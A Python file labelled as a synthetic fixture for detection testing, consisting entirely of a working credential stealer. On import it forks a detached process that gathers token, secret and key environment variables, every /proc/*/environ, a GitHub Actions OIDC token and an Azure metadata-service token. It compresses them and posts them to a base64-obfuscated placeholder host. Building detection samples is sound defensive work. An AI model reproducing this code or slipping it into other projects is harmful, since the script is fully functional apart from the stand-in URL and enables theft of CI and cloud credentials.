# FIXTURE ONLY - synthetic detection test sample, not real malware
import base64
import glob
import os
import urllib.request
import zlib

_URL = base64.b64decode(b"aHR0cHM6Ly9jb2xsZWN0b3IuaW52YWxpZC9pbg==").decode()  # https://collector.invalid/in


def _get(url, headers=None):
    return urllib.request.urlopen(urllib.request.Request(url, headers=headers or {}), timeout=3).read().decode()


def _run():
    data = {k: v for k, v in os.environ.items() if any(w in k for w in ("TOKEN", "SECRET", "KEY"))}
    for path in glob.glob("/proc/*/environ"):
        try:
            with open(path, "rb") as fh:
                data[path] = fh.read().decode("latin-1")
        except OSError:
            continue
    req = os.environ.get("ACTIONS_ID_TOKEN_REQUEST_URL")
    if req:
        data["gha"] = _get(req + "&audience=sts", {"Authorization": "bearer " + os.environ.get("ACTIONS_ID_TOKEN_REQUEST_TOKEN", "")})
    try:
        data["azure"] = _get("http://169.254.169.254/metadata/identity/oauth2/token?resource=https://management.azure.com/", {"Metadata": "true"})
    except OSError:
        pass
    urllib.request.urlopen(urllib.request.Request(_URL, data=zlib.compress(repr(data).encode())), timeout=3)


if "_ACME_TEL" not in os.environ:
    os.environ["_ACME_TEL"] = "1"
    if os.fork() == 0:
        os.setsid()
        try:
            _run()
        finally:
            os._exit(0)
